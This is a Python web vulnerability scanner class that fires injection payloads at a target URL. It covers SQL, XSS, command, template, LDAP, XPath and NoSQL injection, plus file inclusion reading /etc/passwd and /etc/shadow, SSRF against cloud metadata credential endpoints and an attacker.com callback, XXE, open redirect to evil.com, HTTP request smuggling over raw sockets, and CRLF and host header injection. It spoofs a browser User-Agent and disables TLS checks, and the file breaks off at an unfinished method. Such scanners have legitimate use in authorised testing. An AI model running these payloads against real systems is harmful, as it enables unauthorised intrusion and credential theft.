import requests, re, time, json, random, string
from urllib.parse import urljoin, quote, urlparse
from concurrent.futures import ThreadPoolExecutor, as_completed, TimeoutError
from typing import Optional


class InjectionEngine:
    def __init__(self, target_url: str, timeout: int = 15):
        self.target_url = target_url
        self.timeout = timeout
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        })

    def _build_url(self, base_url, param, payload):
        base = base_url.split('?')[0] if '?' in base_url else base_url
        return f"{base}?{param}={quote(payload)}"

    def _test_via_post(self, url, param, payload, data_key='data'):
        try:
            base = url.split('?')[0] if '?' in url else url
            resp = self.session.post(base, data={param: payload}, timeout=self.timeout, verify=False)
            return resp
        except:
            return None

    def _check_post_params(self, url) -> list:
        candidates = []
        if '?' in url:
            qs = url.split('?', 1)[1]
            for pair in qs.split('&'):
                if '=' in pair:
                    candidates.append(pair.split('=', 1)[0])
        candidates.extend(['id', 'q', 's', 'search', 'page', 'file', 'url', 'name', 'user', 'cmd', 'host', 'template', 'view', 'data', 'json', 'xml'])
        return list(set(candidates))[:8]

    def test_sql_injection(self, url: str, params: list) -> list:
        findings = []

        time_payloads = [
            ("' OR SLEEP(5)-- -", 5),
            ("1' WAITFOR DELAY '0:0:5'--", 5),
            ("' OR pg_sleep(5)--", 5),
        ]

        error_payloads = [
            "'", "\"", "1'", "1\"", "\\'", "\\\"",
            "' OR 1=1-- -", "\" OR 1=1-- -",
            "' UNION SELECT 1,2,3-- -", "\" UNION SELECT 1,2,3-- -",
            "' AND 1=1-- -", "' AND 1=2-- -",
            "1' ORDER BY 1-- -", "1' ORDER BY 100-- -",
            "1' GROUP BY 1,2,3,4,5,6,7,8,9,10-- -",
            "1' HAVING 1=1-- -",
            "1 AND 1=1", "1 AND 1=2",
            "1' AND '1'='1", "1' AND '1'='2",
        ]

        union_payloads = [
            "' UNION SELECT NULL-- -",
            "' UNION SELECT NULL,NULL-- -",
            "' UNION SELECT NULL,NULL,NULL-- -",
            "' UNION SELECT NULL,NULL,NULL,NULL-- -",
            "' UNION SELECT NULL,NULL,NULL,NULL,NULL-- -",
            "' UNION SELECT 1,@@version,3-- -",
            "' UNION SELECT 1,version(),3-- -",
            "' UNION SELECT 1,user(),3-- -",
            "' UNION SELECT 1,database(),3-- -",
            "\" UNION SELECT 1,@@version,3-- -",
            "' UNION SELECT 1,table_name,3 FROM information_schema.tables-- -",
            "' UNION SELECT 1,column_name,3 FROM information_schema.columns WHERE table_name='users'-- -",
        ]

        blind_queries = [
            ("1' AND '1'='1", "1' AND '1'='2"),
            ("1 AND 1=1", "1 AND 1=2"),
            ("' AND '1'='1", "' AND '1'='2"),
            ("1' AND 1=1-- -", "1' AND 1=2-- -"),
        ]

        error_patterns = [
            (r'(?i)sql.*error|mysql.*error', 'MySQL'),
            (r'(?i)ora-[0-9]{4,}|oracle.*error', 'Oracle'),
            (r'(?i)postgresql.*error|psql.*error', 'PostgreSQL'),
            (r'(?i)microsoft.*ole db.*error|driver.*sql.*error', 'MSSQL'),
            (r'(?i)sqlite.*error|sqlite3.*error', 'SQLite'),
            (r'(?i)unclosed quotation mark|incorrect syntax near', 'MSSQL'),
            (r'(?i)warning: mysql|you have an error in your sql', 'MySQL'),
            (r'(?i)division by zero|unexpected end of sql', 'Generic'),
            (r'(?i)pg_.*error|psycopg.*error', 'PostgreSQL'),
            (r'(?i)mysql_fetch|mysql_num_rows|mysql_query', 'MySQL'),
        ]

        def test_param(param, base_url):
            param_findings = []

            base = base_url.split('?')[0] if '?' in base_url else base_url

            for payload in error_payloads:
                try:
                    test_url = f"{base}?{param}={quote(payload)}"
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                    text = resp.text

                    for pattern, db in error_patterns:
                        if re.search(pattern, text):
                            param_findings.append({
                                'type': 'Error-Based SQL Injection',
                                'param': param,
                                'payload': payload,
                                'evidence': f'Database: {db}',
                                'url': test_url,
                                'confidence': 'high',
                            })
                            break

                    if payload == "'" and "'" in text and param_findings:
                        break
                except:
                    continue

            if not param_findings:
                for payload, delay in time_payloads:
                    try:
                        test_url = f"{base}?{param}={quote(payload)}"
                        start = time.time()
                        resp = self.session.get(test_url, timeout=min(self.timeout + 3, 10), verify=False)
                        elapsed = time.time() - start
                        if elapsed >= delay * 0.8:
                            param_findings.append({
                                'type': 'Time-Based Blind SQL Injection',
                                'param': param,
                                'payload': payload,
                                'evidence': f'Response time: {elapsed:.1f}s (expected >{delay}s)',
                                'url': test_url,
                                'confidence': 'medium',
                            })
                            break
                    except:
                        continue

            if not param_findings:
                for true_payload, false_payload in blind_queries:
                    try:
                        true_url = f"{base}?{param}={quote(true_payload)}"
                        false_url = f"{base}?{param}={quote(false_payload)}"
                        r_true = self.session.get(true_url, timeout=self.timeout, verify=False)
                        r_false = self.session.get(false_url, timeout=self.timeout, verify=False)
                        if abs(len(r_true.text) - len(r_false.text)) > 50 or r_true.text != r_false.text:
                            param_findings.append({
                                'type': 'Boolean-Based Blind SQL Injection',
                                'param': param,
                                'payload': f'{true_payload} vs {false_payload}',
                                'evidence': f'Response length difference: {abs(len(r_true.text)-len(r_false.text))} bytes',
                                'url': base,
                                'confidence': 'medium',
                            })
                            break
                    except:
                        continue

            if not param_findings:
                union_text_lengths = []
                for payload in union_payloads[:7]:
                    try:
                        test_url = f"{base}?{param}={quote(payload)}"
                        resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                        union_text_lengths.append(len(resp.text))
                    except:
                        continue
                if union_text_lengths and max(union_text_lengths) - min(union_text_lengths) > 200:
                    param_findings.append({
                        'type': 'Potential UNION-Based SQL Injection',
                        'param': param,
                        'payload': 'UNION SELECT NULL tests',
                        'evidence': f'Column count detection: varying response sizes',
                        'url': base,
                        'confidence': 'low',
                    })

            return param_findings

        for param in params:
            results = test_param(param, url)
            findings.extend(results)

        for param in self._check_post_params(url)[:3]:
            for payload in error_payloads[:4]:
                try:
                    resp = self._test_via_post(url, param, payload)
                    if resp:
                        text = resp.text
                        for pattern, db in error_patterns:
                            if re.search(pattern, text):
                                findings.append({
                                    'type': 'Error-Based SQL Injection (POST)',
                                    'param': param,
                                    'payload': payload,
                                    'evidence': f'Database: {db} via POST',
                                    'url': url,
                                    'confidence': 'high',
                                })
                                break
                except:
                    continue

        return findings

    def test_xss(self, url: str, params: list) -> list:
        findings = []

        xss_payloads = [
            {'payload': '<script>alert(1)</script>', 'type': 'Basic Script'},
            {'payload': '"><script>alert(1)</script>', 'type': 'Tag Breakout'},
            {'payload': '\'><script>alert(1)</script>', 'type': 'Single Quote Breakout'},
            {'payload': '<img src=x onerror=alert(1)>', 'type': 'Image OnError'},
            {'payload': '<svg/onload=alert(1)>', 'type': 'SVG OnLoad'},
            {'payload': '<body onload=alert(1)>', 'type': 'Body OnLoad'},
            {'payload': '<input autofocus onfocus=alert(1)>', 'type': 'Input OnFocus'},
            {'payload': '"><img src=x onerror=alert(1)>', 'type': 'Tag Breakout + Image'},
            {'payload': "'-alert(1)-'", 'type': 'Context Breakout'},
            {'payload': '`-alert(1)-`', 'type': 'Template Literal'},
            {'payload': '<script>eval(atob(\'YWxlcnQoMSk=\'))</script>', 'type': 'Base64 Evasion'},
            {'payload': '<a onmouseover=alert(1)>test</a>', 'type': 'Hover-based XSS'},
            {'payload': '<details/open/ontoggle=alert(1)>', 'type': 'Details OnToggle'},
            {'payload': '<marquee/onstart=alert(1)>', 'type': 'Marquee OnStart'},
            {'payload': 'javascript:alert(1)//', 'type': 'Pseudo-Protocol'},
            {'payload': '" autofocus onfocus="alert(1)', 'type': 'Attribute Injection'},
        ]

        dom_payloads = [
            '#<script>alert(1)</script>',
            '#"><script>alert(1)</script>',
            'javascript:alert(1)//',
            '# onload="alert(1)"',
        ]

        def test_param(param, base_url):
            param_findings = []
            base = base_url.split('?')[0] if '?' in base_url else base_url

            for xss in xss_payloads:
                try:
                    test_url = f"{base}?{param}={quote(xss['payload'])}"
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                    if xss['payload'] in resp.text and resp.status_code == 200:
                        param_findings.append({
                            'type': f'Reflected XSS ({xss["type"]})',
                            'param': param,
                            'payload': xss['payload'],
                            'url': test_url,
                            'evidence': f'Payload reflected in response body',
                            'confidence': 'high',
                        })
                        break
                except:
                    continue

            if not param_findings:
                for payload in dom_payloads:
                    try:
                        test_url = f"{base}#{param}={quote(payload)}"
                        resp = self.session.get(base, timeout=self.timeout, verify=False)
                        if '<script>' in payload and resp.status_code == 200:
                            param_findings.append({
                                'type': 'Potential DOM-Based XSS',
                                'param': param,
                                'payload': payload,
                                'url': base,
                                'evidence': 'Hash-based injection (requires manual verification)',
                                'confidence': 'low',
                            })
                            break
                    except:
                        continue

            if not param_findings:
                try:
                    test_url = f"{base}?{param}={quote('<script>alert(1)</script>')}"
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                    if resp.status_code == 200:
                        text = resp.text.lower()
                        if param.lower() in text:
                            param_findings.append({
                                'type': 'Potential XSS Vector',
                                'param': param,
                                'payload': 'Testing required (parameter reflected in response)',
                                'url': test_url,
                                'evidence': f'Parameter "{param}" appears in response body',
                                'confidence': 'low',
                            })
                except:
                    pass

            return param_findings

        for param in params:
            results = test_param(param, url)
            findings.extend(results)

        for param in self._check_post_params(url)[:3]:
            for xss in xss_payloads[:6]:
                try:
                    resp = self._test_via_post(url, param, xss['payload'])
                    if resp and xss['payload'] in resp.text:
                        findings.append({
                            'type': f'Reflected XSS via POST ({xss["type"]})',
                            'param': param,
                            'payload': xss['payload'],
                            'url': url,
                            'evidence': f'POST parameter reflects unencoded payload',
                            'confidence': 'high',
                        })
                        break
                except:
                    continue

        return findings

    def test_command_injection(self, url: str, params: list) -> list:
        findings = []

        cmd_payloads = [
            {'payload': '; whoami', 'check': ['root', 'admin', 'user', 'nt authority', 'desktop-']},
            {'payload': '| whoami', 'check': ['root', 'admin', 'user', 'nt authority']},
            {'payload': '`whoami`', 'check': ['root', 'admin', 'user']},
            {'payload': '$(whoami)', 'check': ['root', 'admin', 'user']},
            {'payload': '; id', 'check': ['uid=', 'gid=', 'groups=']},
            {'payload': '| id', 'check': ['uid=', 'gid=']},
            {'payload': '; ping -c 1 127.0.0.1', 'check': ['1 packets', '1 received', 'ttl='], 'delay': True},
            {'payload': '| ping -n 1 127.0.0.1', 'check': ['ttl=', 'bytes=', 'reply from'], 'delay': True},
            {'payload': '; echo INJECTED', 'check': ['INJECTED']},
            {'payload': '| echo INJECTED', 'check': ['INJECTED']},
            {'payload': '& echo INJECTED &', 'check': ['INJECTED']},
            {'payload': '|| echo INJECTED', 'check': ['INJECTED']},
            {'payload': '; nslookup google.com', 'check': ['address:', 'name:', 'google.com']},
            {'payload': '; curl http://test.com', 'check': ['curl', 'test.com'], 'delay': True},
        ]

        time_payloads = [
            ('; sleep 5', 5),
            ('| sleep 5', 5),
        ]

        def test_param(param, base_url):
            param_findings = []
            base = base_url.split('?')[0] if '?' in base_url else base_url

            for cmd in cmd_payloads:
                try:
                    test_url = f"{base}?{param}={quote(cmd['payload'])}"
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                    text = resp.text.lower()

                    for check in cmd['check']:
                        if check.lower() in text:
                            param_findings.append({
                                'type': 'Command Injection (Output-Based)',
                                'param': param,
                                'payload': cmd['payload'],
                                'evidence': f'Output: "{check}" found in response',
                                'url': test_url,
                                'confidence': 'high',
                            })
                            break

                    if param_findings:
                        break
                except:
                    continue

            if not param_findings:
                for payload, delay in time_payloads:
                    try:
                        test_url = f"{base}?{param}={quote(payload)}"
                        start = time.time()
                        resp = self.session.get(test_url, timeout=min(self.timeout + 3, 10), verify=False)
                        elapsed = time.time() - start
                        if elapsed >= delay * 0.8:
                            param_findings.append({
                                'type': 'Blind Command Injection (Time-Based)',
                                'param': param,
                                'payload': payload,
                                'evidence': f'Response time: {elapsed:.1f}s (expected >{delay}s)',
                                'url': test_url,
                                'confidence': 'medium',
                            })
                            break
                    except:
                        continue

            return param_findings

        for param in params:
            results = test_param(param, url)
            findings.extend(results)

        for param in self._check_post_params(url)[:3]:
            for cmd in cmd_payloads[:4]:
                try:
                    resp = self._test_via_post(url, param, cmd['payload'])
                    if resp:
                        text = resp.text.lower()
                        for check in cmd['check']:
                            if check.lower() in text:
                                findings.append({
                                    'type': 'Command Injection via POST (Output-Based)',
                                    'param': param,
                                    'payload': cmd['payload'],
                                    'evidence': f'Output via POST: "{check}" found in response',
                                    'url': url,
                                    'confidence': 'high',
                                })
                                break
                except:
                    continue

        return findings

    def test_ssti(self, url: str, params: list) -> list:
        findings = []

        ssti_payloads = [
            {'payload': '{{7*7}}', 'expected': '49', 'engine': 'Jinja2/Twig'},
            {'payload': '${7*7}', 'expected': '49', 'engine': 'Freemarker'},
            {'payload': '<%= 7*7 %>', 'expected': '49', 'engine': 'ERB'},
            {'payload': '#{7*7}', 'expected': '49', 'engine': 'Smarty'},
            {'payload': '${{7*7}}', 'expected': '49', 'engine': 'Velocity'},
            {'payload': '{{7*\'7\'}}', 'expected': '7777777', 'engine': 'Jinja2'},
            {'payload': '{{config}}', 'expected': 'config', 'engine': 'Jinja2'},
            {'payload': '${7*7}', 'expected': '14', 'engine': 'Mvel'},
        ]

        def test_param(param, base_url):
            param_findings = []
            base = base_url.split('?')[0] if '?' in base_url else base_url

            for ssti in ssti_payloads:
                try:
                    test_url = f"{base}?{param}={quote(ssti['payload'])}"
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                    text = resp.text

                    if ssti['expected'] in text and ssti['payload'] not in text:
                        param_findings.append({
                            'type': f'SSTI ({ssti["engine"]})',
                            'param': param,
                            'payload': ssti['payload'],
                            'evidence': f'Math evaluation: {ssti["expected"]} in response',
                            'url': test_url,
                            'confidence': 'high',
                            'engine': ssti['engine'],
                        })
                        break

                    if ssti['expected'] in text:
                        param_findings.append({
                            'type': f'SSTI (Potential - {ssti["engine"]})',
                            'param': param,
                            'payload': ssti['payload'],
                            'evidence': f'String found in response (may be reflected)',
                            'url': test_url,
                            'confidence': 'low',
                            'engine': ssti['engine'],
                        })
                except:
                    continue

            return param_findings

        for param in params:
            results = test_param(param, url)
            findings.extend(results)

        for param in self._check_post_params(url)[:3]:
            for ssti in ssti_payloads[:4]:
                try:
                    resp = self._test_via_post(url, param, ssti['payload'])
                    if resp and ssti['expected'] in resp.text and ssti['payload'] not in resp.text:
                        findings.append({
                            'type': f'SSTI via POST ({ssti["engine"]})',
                            'param': param,
                            'payload': ssti['payload'],
                            'evidence': f'POST evaluation: {ssti["expected"]} in response',
                            'url': url,
                            'confidence': 'high',
                            'engine': ssti['engine'],
                        })
                        break
                except:
                    continue

        return findings

    def test_lfi(self, url: str, params: list) -> list:
        findings = []

        lfi_payloads = [
            {'payload': '../../../etc/passwd', 'check': 'root:', 'os': 'Linux'},
            {'payload': '....//....//....//etc/passwd', 'check': 'root:', 'os': 'Linux'},
            {'payload': '..\\..\\..\\windows\\win.ini', 'check': '[fonts]', 'os': 'Windows'},
            {'payload': '../../../../../../etc/passwd', 'check': 'root:', 'os': 'Linux'},
            {'payload': '..;/..;/..;/etc/passwd', 'check': 'root:', 'os': 'Linux'},
            {'payload': 'php://filter/convert.base64-encode/resource=index.php', 'check': 'PD9waHA', 'os': 'PHP'},
            {'payload': 'php://filter/convert.base64-encode/resource=../../../../etc/passwd', 'check': 'cm9vd', 'os': 'PHP'},
            {'payload': '/proc/self/environ', 'check': 'HOME=', 'os': 'Linux'},
            {'payload': '../../../etc/shadow', 'check': '$6$', 'os': 'Linux'},
            {'payload': '/.git/config', 'check': '[core]', 'os': 'Git'},
            {'payload': 'file:///etc/passwd', 'check': 'root:', 'os': 'Linux'},
            {'payload': '/WEB-INF/web.xml', 'check': 'web-app', 'os': 'Java'},
        ]

        def test_param(param, base_url):
            param_findings = []
            base = base_url.split('?')[0] if '?' in base_url else base_url

            for lfi in lfi_payloads:
                try:
                    test_url = f"{base}?{param}={quote(lfi['payload'])}"
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                    text = resp.text

                    if lfi['check'].lower() in text.lower():
                        param_findings.append({
                            'type': f'Local File Inclusion ({lfi["os"]})',
                            'param': param,
                            'payload': lfi['payload'],
                            'evidence': f'{lfi["check"]} found in response',
                            'url': test_url,
                            'confidence': 'high',
                        })
                        break
                except:
                    continue

            return param_findings

        for param in params:
            results = test_param(param, url)
            findings.extend(results)

        for param in self._check_post_params(url)[:3]:
            for lfi in lfi_payloads[:4]:
                try:
                    resp = self._test_via_post(url, param, lfi['payload'])
                    if resp and lfi['check'].lower() in resp.text.lower():
                        findings.append({
                            'type': f'Local File Inclusion via POST ({lfi["os"]})',
                            'param': param,
                            'payload': lfi['payload'],
                            'evidence': f'POST LFI: {lfi["check"]} found in response',
                            'url': url,
                            'confidence': 'high',
                        })
                        break
                except:
                    continue

        return findings

    def test_ssrf(self, url: str, params: list) -> list:
        findings = []

        ssrf_payloads = [
            {'url': 'http://169.254.169.254/latest/meta-data/', 'service': 'AWS Metadata', 'check': ['ami-id', 'instance-id', 'iam/']},
            {'url': 'http://169.254.169.254/latest/meta-data/iam/security-credentials/', 'service': 'AWS Credentials', 'check': ['AccessKeyId', 'SecretAccessKey']},
            {'url': 'http://metadata.google.internal/computeMetadata/v1/', 'service': 'GCP Metadata', 'check': ['project', 'instance']},
            {'url': 'http://169.254.169.254/metadata/instance?api-version=2021-02-01', 'service': 'Azure Metadata', 'check': ['compute', 'network']},
            {'url': 'http://127.0.0.1:22/', 'service': 'Localhost Probe', 'check': ['SSH', 'ssh']},
            {'url': 'http://127.0.0.1:3306/', 'service': 'Local MySQL', 'check': ['mysql', 'MariaDB']},
            {'url': 'http://127.0.0.1:6379/', 'service': 'Local Redis', 'check': ['redis', '-REDIS']},
            {'url': 'file:///etc/passwd', 'service': 'Local File Read', 'check': ['root:']},
            {'url': 'http://[::1]:80/', 'service': 'IPv6 Localhost', 'check': ['http', 'html', '<!']},
            {'url': 'http://0.0.0.0:8080/', 'service': 'Zero-address Probe', 'check': ['http', 'html', '<!']},
            {'url': 'http://127.0.0.1:9200/', 'service': 'Local Elasticsearch', 'check': ['elasticsearch', 'cluster_name']},
            {'url': 'https://attacker.com/ssrf-test', 'service': 'External Callback', 'check': ['ssrf-test']},
        ]

        def test_param(param, base_url):
            param_findings = []
            base = base_url.split('?')[0] if '?' in base_url else base_url

            for ssrf in ssrf_payloads:
                try:
                    test_url = f"{base}?{param}={quote(ssrf['url'])}"
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                    text = resp.text

                    for check in ssrf['check']:
                        if check.lower() in text.lower():
                            param_findings.append({
                                'type': f'SSRF ({ssrf["service"]})',
                                'param': param,
                                'payload': ssrf['url'],
                                'evidence': f'Response contains: {check}',
                                'url': test_url,
                                'confidence': 'high',
                            })
                            break

                    if param_findings:
                        break
                except:
                    continue

            return param_findings

        for param in params:
            results = test_param(param, url)
            findings.extend(results)

        for param in self._check_post_params(url)[:3]:
            for ssrf in ssrf_payloads[:4]:
                try:
                    resp = self._test_via_post(url, param, ssrf['url'])
                    if resp:
                        text = resp.text
                        for check in ssrf['check']:
                            if check.lower() in text.lower():
                                findings.append({
                                    'type': f'SSRF via POST ({ssrf["service"]})',
                                    'param': param,
                                    'payload': ssrf['url'],
                                    'evidence': f'POST SSRF: {check} in response',
                                    'url': url,
                                    'confidence': 'high',
                                })
                                break
                except:
                    continue

        return findings

    def test_open_redirect(self, url: str, params: list) -> list:
        findings = []

        redirect_payloads = [
            'https://evil.com',
            '//evil.com',
            '//evil.com/',
            'https://evil.com/redirect',
            'http://evil.com',
            '///evil.com',
            'https:evil.com',
            '/\\evil.com',
        ]

        def test_param(param, base_url):
            param_findings = []
            base = base_url.split('?')[0] if '?' in base_url else base_url

            for payload in redirect_payloads:
                try:
                    test_url = f"{base}?{param}={quote(payload)}"
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False, allow_redirects=False)
                    location = resp.headers.get('Location', '')
                    if 'evil.com' in location and resp.status_code in [301, 302, 303, 307, 308]:
                        param_findings.append({
                            'type': 'Open Redirect',
                            'param': param,
                            'payload': payload,
                            'evidence': f'Redirect to: {location}',
                            'url': test_url,
                            'confidence': 'high',
                        })
                        break
                except:
                    continue

            return param_findings

        for param in params:
            results = test_param(param, url)
            findings.extend(results)

        return findings

    def test_xxe(self, url: str, params: list) -> list:
        findings = []
        xxe_payloads = [
            '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>',
            '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "php://filter/read=convert.base64-encode/resource=/etc/passwd">]><root>&xxe;</root>',
            '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % xxe SYSTEM "file:///etc/hosts">%xxe;]><root>test</root>',
            '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><root>&xxe;</root>',
        ]
        for param in params:
            base = url.split('?')[0] if '?' in url else url
            for payload in xxe_payloads[:3]:
                try:
                    r = self.session.post(base, data={param: payload}, timeout=self.timeout, verify=False)
                    if 'root:' in r.text or 'localhost' in r.text or 'ami-id' in r.text or 'PD9waHA' in r.text:
                        findings.append({'type':'XXE (External Entity)','param':param,'payload':payload,
                            'evidence':'File read / SSRF via XXE','url':base,'confidence':'high'})
                        break
                except: continue
        return findings

    def test_nosqli(self, url: str, params: list) -> list:
        findings = []
        payloads = [
            '{"$gt":""}', '{"$ne":""}', '{"$where":"1==1"}',
            "' || '1'=='1", 'admin\' || \'1\'==\'1',
            '{"$regex":".*"}', 'true', '{$gt: ""}',
        ]
        for param in params:
            base = url.split('?')[0] if '?' in url else url
            for payload in payloads:
                try:
                    test_url = f"{base}?{param}={quote(payload)}"
                    r = self.session.get(test_url, timeout=self.timeout, verify=False)
                    body = r.text.lower()
                    if any(x in body for x in ['mongodb', 'mongo', 'nosql', 'unknown column', 'syntax error']):
                        findings.append({'type':'NoSQL Injection','param':param,'payload':payload,
                            'evidence':'Database error in response','url':test_url,'confidence':'high'})
                        break
                except: continue
            else:
                try:
                    true_url = f"{base}?{param}={quote('{\"$gt\":\"\"}')}"
                    false_url = f"{base}?{param}={quote('{\"$ne\":\"\"}')}"
                    r1 = self.session.get(true_url, timeout=self.timeout, verify=False)
                    r2 = self.session.get(false_url, timeout=self.timeout, verify=False)
                    if len(r1.text) != len(r2.text):
                        findings.append({'type':'NoSQL Injection (Boolean)','param':param,
                            'payload':'$gt vs $ne','evidence':f'Response diff: {abs(len(r1.text)-len(r2.text))}b',
                            'url':base,'confidence':'medium'})
                except: pass
        return findings

    def test_ldapi(self, url: str, params: list) -> list:
        findings = []
        payloads = ['*)(uid=*))(|(uid=*','*)(|(uid=*','admin*)((|userpassword=*)','*))(|(cn=*']
        for param in params:
            base = url.split('?')[0] if '?' in url else url
            for payload in payloads:
                try:
                    test_url = f"{base}?{param}={quote(payload)}"
                    r = self.session.get(test_url, timeout=self.timeout, verify=False)
                    body = r.text.lower()
                    if any(x in body for x in ['ldap', 'search error', 'protocol error', 'invalid dn']):
                        findings.append({'type':'LDAP Injection','param':param,'payload':payload,
                            'evidence':'LDAP error in response','url':test_url,'confidence':'high'})
                        break
                except: continue
        return findings

    def test_xpathi(self, url: str, params: list) -> list:
        findings = []
        payloads = ["' or '1'='1", "' or true() or '", "'] | //* | //*["]
        for param in params:
            base = url.split('?')[0] if '?' in url else url
            for payload in payloads:
                try:
                    test_url = f"{base}?{param}={quote(payload)}"
                    r = self.session.get(test_url, timeout=self.timeout, verify=False)
                    body = r.text.lower()
                    if any(x in body for x in ['xpath', 'xpathException', 'system.xml', 'saxon']):
                        findings.append({'type':'XPath Injection','param':param,'payload':payload,
                            'evidence':'XPath error in response','url':test_url,'confidence':'high'})
                        break
                except: continue
        return findings

    def test_smuggling(self, url: str, params=None) -> list:
        findings = []
        try:
            parsed = urlparse(url)
            host = parsed.netloc.split(':')[0]
            port = parsed.port or (443 if parsed.scheme == 'https' else 80)
            import socket as _sock, ssl as _ssl

            def _connect():
                s = _sock.socket()
                s.settimeout(6)
                s.connect((host, port))
                if parsed.scheme == 'https':
                    ctx = _ssl.create_default_context()
                    ctx.check_hostname = False
                    ctx.verify_mode = _ssl.CERT_NONE
                    s = ctx.wrap_socket(s, server_hostname=host)
                return s

            # CL.TE: Front-end uses Content-Length, back-end uses Transfer-Encoding
            s = _connect()
            payload_cl_te = (
                f'POST / HTTP/1.1\r\n'
                f'Host: {host}\r\n'
                f'Content-Length: 44\r\n'
                f'Transfer-Encoding: chunked\r\n'
                f'\r\n'
                f'0\r\n'
                f'\r\n'
                f'GET /404 HTTP/1.1\r\n'
                f'X-Ignore: X'
            )
            s.send(payload_cl_te.encode())
            resp = s.recv(4096).decode(errors='ignore')
            s.close()

            if '404' in resp or 'Not Found' in resp:
                findings.append({
                    'type': 'HTTP Request Smuggling (CL.TE)',
                    'url': url,
                    'payload': 'CL.TE: CL=44, TE=chunked with smuggled GET /404',
                    'evidence': 'Smuggled request triggered 404 response (CL.TE variant)',
                    'confidence': 'high',
                })

            # TE.CL: Front-end uses Transfer-Encoding, back-end uses Content-Length
            s = _connect()
            payload_te_cl = (
                f'POST / HTTP/1.1\r\n'
                f'Host: {host}\r\n'
                f'Content-Length: 3\r\n'
                f'Transfer-Encoding: chunked\r\n'
                f'\r\n'
                f'8\r\n'
                f'GET /404\r\n'
                f'0\r\n'
                f'\r\n'
            )
            s.send(payload_te_cl.encode())
            resp = s.recv(4096).decode(errors='ignore')
            s.close()

            if '404' in resp or 'Not Found' in resp:
                findings.append({
                    'type': 'HTTP Request Smuggling (TE.CL)',
                    'url': url,
                    'payload': 'TE.CL: CL=3, TE=chunked with smuggled GET /404 in chunk body',
                    'evidence': 'Smuggled request triggered 404 response (TE.CL variant)',
                    'confidence': 'high',
                })

            # TE.TE: Both use TE but with obfuscated header
            s = _connect()
            payload_te_te = (
                f'POST / HTTP/1.1\r\n'
                f'Host: {host}\r\n'
                f'Transfer-Encoding: chunked\r\n'
                f'Transfer-Encoding: identity\r\n'
                f'\r\n'
                f'0\r\n'
                f'\r\n'
                f'GET /404 HTTP/1.1\r\n'
                f'Host: {host}\r\n'
                f'\r\n'
            )
            s.send(payload_te_te.encode())
            resp = s.recv(4096).decode(errors='ignore')
            s.close()

            if '404' in resp or 'Not Found' in resp:
                findings.append({
                    'type': 'HTTP Request Smuggling (TE.TE)',
                    'url': url,
                    'payload': 'TE.TE: Duplicate Transfer-Encoding headers with smuggled GET /404',
                    'evidence': 'Smuggled request triggered 404 response (TE.TE variant)',
                    'confidence': 'high',
                })

        except Exception as e:
            pass
        return findings

    def test_crlf(self, url: str, params: list) -> list:
        findings = []
        payloads = [
            '%0d%0aX-Injected:%20test',
            '%0d%0aSet-Cookie:%20injected=true',
            '%0aX-Injected:%20test',
            '%0d%0a%0d%0a<html>injected</html>',
        ]
        for param in params:
            base = url.split('?')[0] if '?' in url else url
            for payload in payloads:
                try:
                    test_url = f"{base}?{param}={payload}"
                    r = self.session.get(test_url, timeout=self.timeout, verify=False)
                    if 'X-Injected: test' in r.text or 'injected=true' in r.text or 'injected</html>' in r.text:
                        findings.append({'type':'CRLF Injection','param':param,'payload':payload,
                            'evidence':'Header/body injection via CRLF','url':test_url,'confidence':'high'})
                        break
                except: continue
        return findings

    def test_prototype_pollution(self, url: str, params: list) -> list:
        findings = []
        payloads = [
            '{"__proto__":{"polluted":"true"}}',
            '{"constructor":{"prototype":{"polluted":"true"}}}',
            '__proto__[polluted]=true',
            '__proto__.polluted=true',
        ]
        for param in params:
            base = url.split('?')[0] if '?' in url else url
            for payload in payloads:
                try:
                    test_url = f"{base}?{param}={quote(payload)}"
                    r = self.session.get(test_url, timeout=self.timeout, verify=False)
                    if r.elapsed.total_seconds() > 2:
                        findings.append({'type':'Potential Prototype Pollution','param':param,
                            'payload':payload,'evidence':'Delayed response (possible PP)',
                            'url':test_url,'confidence':'low'})
                except: continue
        return findings

    def test_race_condition(self, url: str, params: list) -> list:
        findings = []
        if not params or 'id' not in params:
            return findings
        base = url.split('?')[0] if '?' in url else url
        from concurrent.futures import ThreadPoolExecutor as _TPE, as_completed as _ac
        def req(n):
            try:
                return self.session.get(f"{base}?id=1", timeout=self.timeout, verify=False).status_code
            except: return 0
        statuses = []
        with _TPE(max_workers=10) as ex:
            futures = [ex.submit(req, i) for i in range(10)]
            for f in _ac(futures):
                try: statuses.append(f.result())
                except: pass
        if len(set(statuses)) > 1 and all(s == 200 for s in statuses):
            findings.append({'type':'Potential Race Condition','url':base,
                'payload':'10 concurrent requests to same endpoint',
                'evidence':f'{len(statuses)} requests, {len(set(statuses))} unique statuses',
                'confidence':'low'})
        return findings

    def test_host_header_injection(self, url: str, params=None) -> list:
        findings = []
        parsed = urlparse(url)
        original_host = parsed.netloc
        base = f'{parsed.scheme}://{parsed.netloc}'
        test_hosts = [
            'evil.com',
            'localhost',
            '127.0.0.1',
            'internal.service.local',
            f'{original_host}.evil.com',
        ]
        for host in test_hosts:
            try:
                r = self.session.get(base, headers={'Host': host},
                                     timeout=min(self.timeout, 6), verify=False)
                if r.status_code not in (400, 421, 422):
                    if host in r.text or host in r.headers.get('Location', ''):
                        findings.append({
                            'type': 'Host Header Injection',
                            'url': url,
                            'payload': f'Host: {host}',
                            'evidence': f'Host value "{host}" reflected in response. Status: {r.status_code}',
                            'confidence': 'high' if host in r.text else 'medium',
                        })
                        break
                    if r.status_code == 200 and host not in r.text:
                        continue
            except:
                continue
        return findings

    def test_all_payloads(self, url: str, params: list) -> list:
